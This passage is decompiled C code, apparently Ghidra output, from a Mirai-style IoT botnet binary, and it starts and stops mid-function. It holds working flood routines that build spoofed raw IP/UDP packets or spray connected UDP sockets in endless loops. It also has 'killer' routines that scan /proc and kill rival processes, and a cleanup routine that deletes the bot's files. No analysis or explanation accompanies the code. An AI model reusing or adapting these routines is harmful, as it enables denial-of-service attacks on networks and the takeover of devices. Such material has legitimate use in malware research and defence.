                *(undefined2 *)psVar22->sa_data = *(undefined2 *)((int)__buf + 0x16);
                sendto(__fd,__buf,0x40,0x4000,psVar22,0x10);
              }
              sVar23 = sVar23 + 1;
              psVar22 = (sockaddr *)(psVar22[1].sa_data + 6);
            } while (sVar23 != param_1);
          }
        }
        close(__fd);
        if (param_1 != 0) {
          sVar23 = 0;
          do {
            iVar16 = sVar23 * 4;
            sVar23 = sVar23 + 1;
            free(*(void **)((int)__ptr + iVar16));
          } while (sVar23 != param_1);
        }
      }
    }
    free(__ptr);
  }
  return;
}

// ---- attack_udp_vse @ 0000bfa8 ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  undefined2 uVar9;
  void *pvVar10;
  int iVar11;
  int __fd;
  int iVar12;
  void *pvVar13;
  uint uVar14;
  undefined4 uVar15;
  uint uVar16;
  byte *pbVar17;
  sockaddr *__addr;
  uint local_30;
  int local_2c [2];
  
  pvVar10 = calloc(param_1,4);
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar6 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,7,0x6987);
  cVar5 = attack_get_opt_int(param_3,param_4,0x1e,0);
  table_unlock_val(3);
  iVar11 = table_retrieve_val(3,&local_30);
  if (((iVar11 != 0) && (0 < (int)local_30)) && ((int)local_30 < 0x65)) {
    __fd = socket(2,3,0xff);
    if (__fd == -1) {
      table_lock_val(3);
      return;
    }
    local_2c[0] = 1;
    iVar12 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar12 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar12 = local_2c[0];
          pvVar13 = calloc(0x80,1);
          *(void **)((int)pvVar10 + iVar12 * 4) = pvVar13;
          pbVar17 = *(byte **)((int)pvVar10 + local_2c[0] * 4);
          if (pbVar17 != (byte *)0x0) {
            *pbVar17 = *pbVar17 & 0x4f | 0x40;
            *pbVar17 = *pbVar17 & 0xf5 | 5;
            pbVar17[1] = bVar2;
            iVar12 = local_30 * 0x10000 + 0x200000;
            *(ushort *)(pbVar17 + 2) =
                 (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
            iVar12 = ((local_30 & 0xffff) + 0xc) * 0x10000;
            pbVar17[8] = bVar3;
            uVar14 = (uint)iVar12 >> 8;
            uVar16 = (uint)iVar12 >> 0x18;
            if (cVar4 != '\0') {
              iVar12 = 0x40;
            }
            pbVar17[9] = 0x11;
            if (cVar4 != '\0') {
              *(short *)(pbVar17 + 6) = (short)iVar12;
            }
            *(undefined4 *)(pbVar17 + 0xc) = *DAT_0000c454;
            uVar15 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
            *(ushort *)(pbVar17 + 4) = uVar6 >> 8 | uVar6 << 8;
            *(undefined4 *)(pbVar17 + 0x10) = uVar15;
            pbVar17[0x1c] = 0xff;
            pbVar17[0x1d] = 0xff;
            pbVar17[0x1e] = 0xff;
            pbVar17[0x1f] = 0xff;
            *(ushort *)(pbVar17 + 0x18) = (ushort)uVar14 | (ushort)(byte)uVar16;
            *(ushort *)(pbVar17 + 0x14) = uVar7 >> 8 | uVar7 << 8;
            *(ushort *)(pbVar17 + 0x16) = uVar8 >> 8 | uVar8 << 8;
            util_memcpy(pbVar17 + 0x20,iVar11,local_30);
          }
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      table_lock_val(3);
      piVar1 = DAT_0000c458;
      while (*piVar1 == 0) {
        local_2c[0] = 0;
        if (param_1 != 0) {
          local_2c[0] = 0;
          do {
            pvVar13 = *(void **)((int)pvVar10 + local_2c[0] * 4);
            if (pvVar13 != (void *)0x0) {
              iVar11 = local_2c[0] * 0x18 + param_2;
              if (*(byte *)(iVar11 + 0x14) < 0x20) {
                uVar16 = *(uint *)(iVar11 + 0x10);
                uVar14 = rand_next();
                uVar14 = (uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 |
                         uVar16 << 0x18) +
                         (uVar14 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
                *(uint *)((int)pvVar13 + 0x10) =
                     uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 |
                     uVar14 * 0x1000000;
              }
              if (uVar6 == 0xffff) {
                uVar9 = rand_next();
                *(undefined2 *)((int)pvVar13 + 4) = uVar9;
              }
              if (uVar7 == 0xffff) {
                uVar9 = rand_next();
                *(undefined2 *)((int)pvVar13 + 0x14) = uVar9;
              }
              if (uVar8 == 0xffff) {
                uVar9 = rand_next();
                *(undefined2 *)((int)pvVar13 + 0x16) = uVar9;
              }
              if (cVar5 != '\0') {
                uVar15 = rand_next();
                *(undefined4 *)((int)pvVar13 + 0xc) = uVar15;
              }
              *(undefined2 *)((int)pvVar13 + 10) = 0;
              uVar9 = checksum_generic(pvVar13,0x14);
              *(undefined2 *)((int)pvVar13 + 10) = uVar9;
              *(undefined2 *)((int)pvVar13 + 0x1a) = 0;
              uVar9 = checksum_tcpudp(pvVar13,(int)pvVar13 + 0x14,
                                      *(undefined2 *)((int)pvVar13 + 0x18),local_30 + 0xc);
              *(undefined2 *)((int)pvVar13 + 0x1a) = uVar9;
              __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
              *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar13 + 0x16);
              sendto(__fd,pvVar13,local_30 + 0x20,0x4000,__addr,0x10);
            }
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        }
      }
      close(__fd);
      return;
    }
    close(__fd);
  }
  table_lock_val(3);
  return;
}

// ---- attack_method_nudp @ 0000c488 ----

void attack_method_nudp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *__ptr;
  void *__ptr_00;
  uint uVar4;
  int __fd;
  void *pvVar5;
  size_t sVar6;
  uint uVar7;
  sockaddr *__addr;
  int iVar8;
  int iVar9;
  ushort local_9c;
  undefined4 auStack_94 [23];
  sockaddr local_38;
  
  memcpy(auStack_94,DAT_0000c798,0x5c);
  __ptr = calloc(param_1,4);
  __ptr_00 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  attack_get_opt_int(param_3,param_4,0,0x400);
  attack_get_opt_int(param_3,param_4,1,1);
  if (param_1 != 0) {
    sVar6 = (size_t)(__ptr_00 == (void *)0x0 || __ptr == (void *)0x0);
    local_38.sa_data[10] = '\0';
    local_38.sa_data[0xb] = '\0';
    local_38.sa_data[0xc] = '\0';
    local_38.sa_data[0xd] = '\0';
    local_38.sa_family = 0;
    local_38.sa_data[0] = '\0';
    local_38.sa_data[1] = '\0';
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data[6] = '\0';
    local_38.sa_data[7] = '\0';
    local_38.sa_data[8] = '\0';
    local_38.sa_data[9] = '\0';
    if (__ptr_00 == (void *)0x0 || __ptr == (void *)0x0) {
      free(__ptr);
      free(__ptr_00);
    }
    else {
      do {
        *(undefined4 *)((int)__ptr_00 + sVar6 * 4) = 0xffffffff;
        sVar6 = sVar6 + 1;
      } while (sVar6 != param_1);
      if (uVar4 * 0x10000 == -0x10000) {
        local_9c = rand_next();
      }
      else {
        local_9c = (ushort)(byte)(uVar4 * 0x10000 >> 0x18) | (ushort)((uVar4 & 0xff) << 8);
      }
      piVar1 = DAT_0000c79c;
      if (param_1 != 0) {
        sVar6 = 0;
        iVar8 = 0;
        iVar9 = 0;
        do {
          pvVar5 = calloc(0xffff,1);
          *(void **)(iVar8 + (int)__ptr) = pvVar5;
          if (uVar2 == 0xffff) {
            uVar3 = rand_next();
            *(undefined2 *)(param_2 + iVar9 + 2) = uVar3;
          }
          else {
            *(ushort *)(param_2 + iVar9 + 2) = uVar2 >> 8 | uVar2 << 8;
          }
          __addr = (sockaddr *)(param_2 + iVar9);
          __fd = socket(2,2,0);
          *(int *)(iVar8 + (int)__ptr_00) = __fd;
          if (__fd != -1) {
            local_38.sa_data[2] = '\0';
            local_38.sa_data[3] = '\0';
            local_38.sa_data[4] = '\0';
            local_38.sa_data[5] = '\0';
            local_38.sa_data._0_2_ = local_9c;
            local_38.sa_family = 2;
            bind(__fd,&local_38,0x10);
            if ((byte)__addr[1].sa_data[2] < 0x20) {
              uVar7._0_2_ = __addr[1].sa_family;
              uVar7._2_1_ = __addr[1].sa_data[0];
              uVar7._3_1_ = __addr[1].sa_data[1];
              uVar4 = rand_next();
              uVar4 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 |
                      uVar7 << 0x18) + (uVar4 >> __addr[1].sa_data[2]);
              *(uint *)(__addr->sa_data + 2) =
                   uVar4 >> 0x18 | (uVar4 & 0xff0000) >> 8 | (uVar4 & 0xff00) << 8 |
                   uVar4 * 0x1000000;
            }
            connect(*(int *)(iVar8 + (int)__ptr_00),__addr,0x10);
          }
          sVar6 = sVar6 + 1;
          iVar8 = iVar8 + 4;
          iVar9 = iVar9 + 0x18;
          piVar1 = DAT_0000c79c;
        } while (sVar6 != param_1);
      }
      while (*piVar1 == 0) {
        if (param_1 != 0) {
          uVar4 = 0;
          do {
            iVar8 = *(int *)((int)__ptr_00 + uVar4 * 4);
            if (-1 < iVar8) {
              iVar9 = uVar4 + (uint)((ulonglong)uVar4 * (ulonglong)DAT_0000c7a0 >> 0x24) * -0x17;
              send(iVar8,(void *)auStack_94[iVar9],*(size_t *)(DAT_0000c7a4 + iVar9 * 4),0x4000);
            }
            uVar4 = uVar4 + 1;
          } while (uVar4 != param_1);
        }
      }
      if (param_1 != 0) {
        sVar6 = 0;
        do {
          iVar8 = *(int *)((int)__ptr_00 + sVar6 * 4);
          sVar6 = sVar6 + 1;
          if (-1 < iVar8) {
            close(iVar8);
          }
        } while (sVar6 != param_1);
      }
      free(__ptr);
      free(__ptr_00);
    }
  }
  return;
}

// ---- attack_udp_thread @ 0000c7a8 ----

void attack_udp_thread(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  short sVar2;
  undefined2 uVar3;
  uint uVar4;
  uint uVar5;
  int *__ptr;
  int __fd;
  int extraout_r1;
  int iVar6;
  int extraout_r1_00;
  uint extraout_r2;
  uint uVar7;
  int iVar8;
  ushort extraout_r3;
  int iVar9;
  sockaddr *__addr;
  int iVar10;
  int iVar11;
  pthread_t *ppVar12;
  bool bVar13;
  ushort local_1d4;
  pthread_t local_1c8 [100];
  sockaddr local_38;
  
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar2 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar5 = attack_get_opt_int(param_3,param_4,1,1);
  if (sVar2 == 0) {
    sVar2 = 1;
  }
  bVar13 = (uVar4 & 0xffff) != 0xffff;
  uVar7 = extraout_r2;
  local_1d4 = extraout_r3;
  if (bVar13) {
    uVar7 = uVar4 & 0xff;
    local_1d4 = (ushort)(byte)(uVar4 >> 8);
  }
  if (bVar13) {
    local_1d4 = local_1d4 | (ushort)(uVar7 << 8);
  }
  else {
    local_1d4 = rand_next();
  }
  iVar11 = param_1 * 2;
  if (99 < iVar11) {
    iVar11 = 100;
  }
  if (iVar11 != 0) {
    ppVar12 = local_1c8;
    iVar10 = 0;
    do {
      *ppVar12 = 0;
      local_38.sa_family = 0;
      local_38.sa_data[0] = '\0';
      local_38.sa_data[1] = '\0';
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data[6] = '\0';
      local_38.sa_data[7] = '\0';
      local_38.sa_data[8] = '\0';
      local_38.sa_data[9] = '\0';
      local_38.sa_data[10] = '\0';
      local_38.sa_data[0xb] = '\0';
      local_38.sa_data[0xc] = '\0';
      local_38.sa_data[0xd] = '\0';
      if (uVar1 == 0xffff) {
        __aeabi_idivmod(iVar10,param_1);
        __addr = (sockaddr *)(extraout_r1_00 * 0x18 + param_2);
        uVar3 = rand_next();
        *(undefined2 *)__addr->sa_data = uVar3;
        __fd = socket(2,2,0x11);
      }
      else {
        __aeabi_idivmod(iVar10,param_1);
        __addr = (sockaddr *)(extraout_r1 * 0x18 + param_2);
        *(ushort *)__addr->sa_data = uVar1 >> 8 | uVar1 << 8;
        __fd = socket(2,2,0x11);
      }
      if (__fd == -1) break;
      local_38.sa_data._0_2_ = local_1d4;
      local_38.sa_family = 2;
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      bind(__fd,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar7._0_2_ = __addr[1].sa_family;
        uVar7._2_1_ = __addr[1].sa_data[0];
        uVar7._3_1_ = __addr[1].sa_data[1];
        uVar4 = rand_next();
        uVar4 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18) +
                (uVar4 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar4 >> 0x18 | (uVar4 & 0xff0000) >> 8 | (uVar4 & 0xff00) << 8 | uVar4 * 0x1000000;
      }
      connect(__fd,__addr,0x10);
      __ptr = (int *)calloc(1,0x24);
      if (__ptr == (int *)0x0) {
LAB_0000ca2c:
        close(__fd);
      }
      else {
        *__ptr = iVar10;
        __ptr[1] = __fd;
        iVar6 = *(int *)(__addr->sa_data + 2);
        iVar8 = *(int *)(__addr->sa_data + 6);
        iVar9 = *(int *)(__addr->sa_data + 10);
        __ptr[2] = *(int *)__addr;
        __ptr[3] = iVar6;
        __ptr[4] = iVar8;
        __ptr[5] = iVar9;
        *(short *)(__ptr + 6) = sVar2;
        __ptr[7] = uVar5 & 0xff;
        iVar6 = attack_pthread_create(ppVar12,0,DAT_0000ca94,__ptr);
        if (iVar6 != 0) {
          free(__ptr);
          goto LAB_0000ca2c;
        }
      }
      iVar10 = iVar10 + 1;
      ppVar12 = ppVar12 + 1;
    } while (iVar10 != iVar11);
    iVar10 = 0;
    do {
      while( true ) {
        ppVar12 = local_1c8 + iVar10;
        iVar10 = iVar10 + 1;
        if (*ppVar12 == 0) break;
        pthread_join(*ppVar12,(void **)0x0);
        if (iVar10 == iVar11) {
          return;
        }
      }
    } while (iVar10 != iVar11);
  }
  return;
}

// ---- attack_udp_stdhex @ 0000ca98 ----

void attack_udp_stdhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  uint uVar6;
  void *__ptr;
  void *__ptr_00;
  void *__ptr_01;
  int __fd;
  uint __n;
  uint uVar7;
  void *__buf;
  sockaddr *__addr;
  int iVar8;
  int iVar9;
  size_t sVar10;
  ushort local_44;
  sockaddr local_38;
  
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x5b4);
  cVar2 = attack_get_opt_int(param_3,param_4,1,1);
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  __ptr = malloc(0xffff);
  if (param_1 != 0) {
    if (uVar4 == 0) {
      __n = 1;
    }
    else {
      __n = (uint)uVar4;
    }
    if (__ptr != (void *)0x0) {
      __ptr_00 = calloc(param_1,4);
      __ptr_01 = calloc(param_1,4);
      if (__ptr_01 != (void *)0x0 && __ptr_00 != (void *)0x0) {
        if ((uVar6 & 0xffff) == 0xffff) {
          local_44 = rand_next();
        }
        else {
          local_44 = (ushort)(byte)(uVar6 >> 8) | (ushort)((uVar6 & 0xff) << 8);
        }
        if (param_1 != 0) {
          sVar10 = 0;
          iVar8 = 0;
          iVar9 = 0;
          do {
            *(undefined4 *)(iVar8 + (int)__ptr_01) = 0xffffffff;
            if (uVar3 == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)(param_2 + iVar9 + 2) = uVar5;
            }
            else {
              *(ushort *)(param_2 + iVar9 + 2) = uVar3 >> 8 | uVar3 << 8;
            }
            __addr = (sockaddr *)(param_2 + iVar9);
            __fd = socket(2,2,0);
            sVar10 = sVar10 + 1;
            iVar9 = iVar9 + 0x18;
            *(int *)(iVar8 + (int)__ptr_01) = __fd;
            if (__fd != -1) {
              local_38.sa_data[2] = '\0';
              local_38.sa_data[3] = '\0';
              local_38.sa_data[4] = '\0';
              local_38.sa_data[5] = '\0';
              local_38.sa_data._0_2_ = local_44;
              local_38.sa_family = 2;
              bind(__fd,&local_38,0x10);
              if ((byte)__addr[1].sa_data[2] < 0x20) {
                uVar7._0_2_ = __addr[1].sa_family;
                uVar7._2_1_ = __addr[1].sa_data[0];
                uVar7._3_1_ = __addr[1].sa_data[1];
                uVar6 = rand_next();
                uVar6 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 |
                        uVar7 << 0x18) + (uVar6 >> __addr[1].sa_data[2]);
                *(uint *)(__addr->sa_data + 2) =
                     uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                     uVar6 * 0x1000000;
              }
              connect(*(int *)(iVar8 + (int)__ptr_01),__addr,0x10);
            }
            iVar8 = iVar8 + 4;
          } while (sVar10 != param_1);
        }
        rand_str(__ptr,0xffff);
        piVar1 = DAT_0000cdcc;
        while (*piVar1 == 0) {
          uVar6 = rand_next();
          __buf = *(void **)(DAT_0000cdd0 + (uVar6 & 7) * 4);
          if ((__buf == (void *)0x0) && (__buf = __ptr, cVar2 != '\0')) {
            rand_str(__ptr,__n);
          }
          if (param_1 != 0) {
            sVar10 = 0;
            do {
              iVar8 = *(int *)((int)__ptr_01 + sVar10 * 4);
              sVar10 = sVar10 + 1;
              if (-1 < iVar8) {
                send(iVar8,__buf,__n,0x4000);
              }
            } while (sVar10 != param_1);
          }
        }
        if (param_1 != 0) {
          sVar10 = 0;
          do {
            iVar8 = *(int *)((int)__ptr_01 + sVar10 * 4);
            sVar10 = sVar10 + 1;
            if (-1 < iVar8) {
              close(iVar8);
            }
          } while (sVar10 != param_1);
        }
      }
      free(__ptr_00);
      free(__ptr_01);
      free(__ptr);
    }
  }
  return;
}

// ---- killer_kill @ 0000da14 ----

void killer_kill(void)

{
  *DAT_0000da24 = 1;
  return;
}

// ---- killer_exe @ 0000db68 ----

void killer_exe(void)

{
  undefined4 *puVar1;
  __pid_t _Var2;
  DIR *__dirp;
  dirent *pdVar3;
  int __pid;
  __pid_t _Var4;
  int iVar5;
  ssize_t sVar6;
  char *pcVar7;
  int iVar8;
  int unaff_r5;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  char acStack_928 [1024];
  char acStack_528 [1024];
  char acStack_128 [256];
  int local_28;
  int local_24;
  
  _Var2 = getpid();
  __dirp = opendir(DAT_0000dde8);
  if (__dirp == (DIR *)0x0) {
    perror(DAT_0000de00);
  }
  else {
LAB_0000db88:
    pdVar3 = readdir(__dirp);
    if (pdVar3 != (dirent *)0x0) {
      __pid = atoi(pdVar3->d_name);
      bVar11 = _Var2 == __pid;
      iVar5 = _Var2 - __pid;
      if (!bVar11) {
        iVar5 = __pid;
      }
      bVar9 = iVar5 < 0;
      bVar12 = __pid == 0;
      bVar10 = bVar11 && SBORROW4(_Var2,__pid);
      if ((!bVar11 && !bVar12) && bVar9 == bVar10) {
        unaff_r5 = 0;
      }
      if ((bVar11 || bVar12) || bVar9 != bVar10) {
        unaff_r5 = 1;
      }
      if (((((!bVar11 && !bVar12) && bVar9 == bVar10) && (__pid != *DAT_0000ddec)) &&
          (_Var4 = getppid(), _Var4 != __pid)) && (__pid != 1)) {
        _Var4 = getppid();
        if (__pid < 2) {
LAB_0000dc58:
          snprintf(acStack_528,0x400,DAT_0000ddf0,__pid);
          sVar6 = readlink(acStack_528,acStack_928,0x3ff);
          iVar5 = DAT_0000ddf4;
          if (sVar6 != -1) {
            acStack_928[sVar6] = '\0';
            iVar8 = 0;
            do {
              pcVar7 = strstr(acStack_928,*(char **)(iVar8 + iVar5));
              puVar1 = DAT_0000ddf8;
              iVar8 = iVar8 + 4;
              unaff_r5 = iVar5;
              if (pcVar7 != (char *)0x0) goto LAB_0000db88;
            } while (iVar8 != 0xbc);
            pcVar7 = strstr(acStack_928,(char *)*DAT_0000ddf8);
            if ((((pcVar7 != (char *)0x0) ||
                 (pcVar7 = strstr(acStack_928,(char *)puVar1[1]), pcVar7 != (char *)0x0)) ||
                ((pcVar7 = strstr(acStack_928,(char *)puVar1[2]), pcVar7 != (char *)0x0 ||
                 ((pcVar7 = strstr(acStack_928,(char *)puVar1[3]), pcVar7 != (char *)0x0 ||
                  (pcVar7 = strstr(acStack_928,(char *)puVar1[4]), pcVar7 != (char *)0x0)))))) ||
               ((pcVar7 = strstr(acStack_928,(char *)puVar1[5]), pcVar7 != (char *)0x0 ||
                ((((pcVar7 = strstr(acStack_928,(char *)puVar1[6]), pcVar7 != (char *)0x0 ||
                   (pcVar7 = strstr(acStack_928,(char *)puVar1[7]), pcVar7 != (char *)0x0)) ||
                  (pcVar7 = strstr(acStack_928,(char *)puVar1[8]), pcVar7 != (char *)0x0)) ||
                 (pcVar7 = strstr(acStack_928,(char *)puVar1[9]), pcVar7 != (char *)0x0)))))) {
              snprintf(acStack_128,0x100,DAT_0000ddfc,acStack_928,__pid);
              kill(__pid,9);
            }
          }
        }
        else if (__pid != _Var4) {
          iVar5 = __pid;
          iVar8 = unaff_r5;
          do {
            iVar5 = read_status_ids(iVar5,&local_24,&local_28);
            unaff_r5 = iVar8 + 1;
            if (iVar5 == 0) goto LAB_0000dc58;
            if (_Var4 == local_24) break;
            iVar5 = local_24;
            if (7 < unaff_r5) {
              iVar5 = 0;
            }
            if (unaff_r5 == 7 || iVar8 + -6 < 0 != SBORROW4(unaff_r5,7)) {
              iVar5 = 1;
            }
            if (local_28 < 2) {
              iVar5 = 0;
            }
            if (iVar5 == 0) goto LAB_0000dc58;
            iVar5 = local_28;
            iVar8 = unaff_r5;
          } while (_Var4 != local_28);
        }
      }
      goto LAB_0000db88;
    }
    closedir(__dirp);
  }
  return;
}

// ---- killer_maps @ 0000de04 ----

void killer_maps(void)

{
  __pid_t _Var1;
  DIR *__dirp;
  dirent *pdVar2;
  int __pid;
  __pid_t _Var3;
  int iVar4;
  FILE *__stream;
  char *pcVar5;
  int iVar6;
  int iVar7;
  int unaff_r5;
  bool bVar8;
  bool bVar9;
  char acStack_928 [1024];
  char acStack_528 [1024];
  char acStack_128 [256];
  int local_28;
  int local_24;
  
  _Var1 = getpid();
  __dirp = opendir(DAT_0000e000);
  if (__dirp != (DIR *)0x0) {
LAB_0000de24:
    pdVar2 = readdir(__dirp);
    if (pdVar2 != (dirent *)0x0) {
      while( true ) {
        __pid = atoi(pdVar2->d_name);
        bVar9 = SBORROW4(_Var1,__pid);
        iVar4 = _Var1 - __pid;
        bVar8 = _Var1 == __pid;
        if (!bVar8) {
          bVar9 = SBORROW4(__pid,1);
          iVar4 = __pid + -1;
        }
        if ((!bVar8 && __pid != 1) && iVar4 < 0 == bVar9) {
          unaff_r5 = 0;
        }
        if ((bVar8 || __pid == 1) || iVar4 < 0 != bVar9) break;
        if ((__pid == *DAT_0000e004) || (_Var3 = getppid(), _Var3 == __pid)) goto LAB_0000de24;
        _Var3 = getppid();
        if (1 < __pid) {
          if (__pid == _Var3) goto LAB_0000de24;
          iVar4 = __pid;
          iVar7 = unaff_r5;
          while( true ) {
            iVar4 = read_status_ids(iVar4,&local_24,&local_28);
            unaff_r5 = iVar7 + 1;
            if (iVar4 == 0) break;
            if (_Var3 == local_24) goto LAB_0000de24;
            iVar4 = local_24;
            if (7 < unaff_r5) {
              iVar4 = 0;
            }
            if (unaff_r5 == 7 || iVar7 + -6 < 0 != SBORROW4(unaff_r5,7)) {
              iVar4 = 1;
            }
            if (local_28 < 2) {
              iVar4 = 0;
            }
            if (iVar4 == 0) break;
            iVar4 = local_28;
            iVar7 = unaff_r5;
            if (_Var3 == local_28) goto LAB_0000de24;
          }
        }
        snprintf(acStack_528,0x400,DAT_0000e008,__pid);
        __stream = fopen(acStack_528,DAT_0000e00c);
        if (__stream == (FILE *)0x0) goto LAB_0000de24;
        iVar4 = unaff_r5;
LAB_0000df24:
        pcVar5 = fgets(acStack_928,0x400,__stream);
        unaff_r5 = iVar4;
        iVar4 = DAT_0000e010;
        while (DAT_0000e010 = iVar4, pcVar5 != (char *)0x0) {
          iVar7 = 0;
          do {
            pcVar5 = strstr(acStack_928,*(char **)(iVar7 + iVar4));
            unaff_r5 = DAT_0000e014;
            iVar7 = iVar7 + 4;
            if (pcVar5 != (char *)0x0) goto LAB_0000df24;
          } while (iVar7 != 0xbc);
          iVar7 = 0;
          do {
            pcVar5 = strstr(acStack_928,*(char **)(iVar7 + unaff_r5));
            iVar7 = iVar7 + 4;
            if (pcVar5 != (char *)0x0) {
              snprintf(acStack_128,0x100,DAT_0000e018,acStack_928,__pid);
              iVar6 = kill(__pid,9);
              iVar4 = unaff_r5;
              if (iVar6 == 0) goto LAB_0000df24;
            }
          } while (iVar7 != 0x28);
          pcVar5 = fgets(acStack_928,0x400,__stream);
          iVar4 = DAT_0000e010;
        }
        fclose(__stream);
        pdVar2 = readdir(__dirp);
        if (pdVar2 == (dirent *)0x0) goto LAB_0000dfec;
      }
      unaff_r5 = 1;
      goto LAB_0000de24;
    }
LAB_0000dfec:
    closedir(__dirp);
  }
  return;
}

// ---- killer_init @ 0000e01c ----

void killer_init(void)

{
  int *piVar1;
  int *piVar2;
  __pid_t _Var3;
  int iVar4;
  
  _Var3 = fork();
  if (_Var3 != 0) {
    return;
  }
  _Var3 = getpid();
  *DAT_0000e0bc = _Var3;
  prctl(1,1);
  _Var3 = getppid();
  piVar2 = DAT_0000e0c4;
  piVar1 = DAT_0000e0c0;
  if (_Var3 == 1) {
    _exit(0);
  }
  if (*DAT_0000e0c0 == 0) {
    iVar4 = *DAT_0000e0c4;
    while (iVar4 == 0) {
      killer_exe();
      killer_maps();
      usleep(300000);
      if (*piVar1 != 0) break;
      iVar4 = *piVar2;
    }
  }
  _exit(0);
}

// ---- bot_exit_clean @ 0000e15c ----

void bot_exit_clean(int param_1)

{
  undefined4 *puVar1;
  char *pcVar2;
  FILE *__stream;
  FILE *__stream_00;
  char *pcVar3;
  __pid_t _Var4;
  __pid_t _Var5;
  char **ppcVar6;
  char **ppcVar7;
  int iVar8;
  char acStack_20d4 [4200];
  char acStack_106c [4096];
  char *local_6c;
  char *local_68 [4];
  undefined4 uStack_58;
  undefined4 uStack_54;
  undefined4 uStack_50;
  undefined4 uStack_4c;
  undefined4 uStack_48;
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  char *local_38;
  char *local_34 [4];
  
  puVar1 = DAT_0000e440;
  *DAT_0000e440 = 1;
  attack_kill_all_and_wait();
  killer_kill();
  if (param_1 != 0) {
    local_68[0] = (char *)DAT_0000e444[1];
    local_68[1] = (char *)DAT_0000e444[2];
    local_68[2] = (char *)DAT_0000e444[3];
    ppcVar6 = &local_6c;
    local_68[3] = (char *)DAT_0000e444[4];
    uStack_58 = DAT_0000e444[5];
    uStack_54 = DAT_0000e444[6];
    uStack_50 = DAT_0000e444[7];
    uStack_4c = DAT_0000e444[8];
    uStack_48 = DAT_0000e444[9];
    uStack_44 = DAT_0000e444[10];
    uStack_40 = DAT_0000e444[0xb];
    local_3c = DAT_0000e444[0xc];
    local_38 = (char *)*DAT_0000e448;
    local_34[0] = (char *)DAT_0000e448[1];
    local_34[1] = (char *)DAT_0000e448[2];
    local_34[2] = (char *)DAT_0000e448[3];
    ppcVar7 = &local_38;
    pcVar2 = (char *)*DAT_0000e444;
    local_6c = pcVar2;
    while (pcVar2 != (char *)0x0) {
      unlink(pcVar2);
      ppcVar6 = ppcVar6 + 1;
      pcVar2 = *ppcVar6;
    }
    if (*DAT_0000e44c == '\0') {
      unlink(DAT_0000e450);
      rmdir(DAT_0000e454);
      pcVar2 = local_38;
    }
    else {
      unlink(DAT_0000e44c);
      unlink(DAT_0000e450);
      rmdir(DAT_0000e454);
      pcVar2 = local_38;
    }
    while (pcVar2 != (char *)0x0) {
      __stream = fopen(pcVar2,DAT_0000e458);
      if (__stream != (FILE *)0x0) {
        snprintf(acStack_20d4,0x1068,DAT_0000e45c,pcVar2);
        __stream_00 = fopen(acStack_20d4,DAT_0000e460);
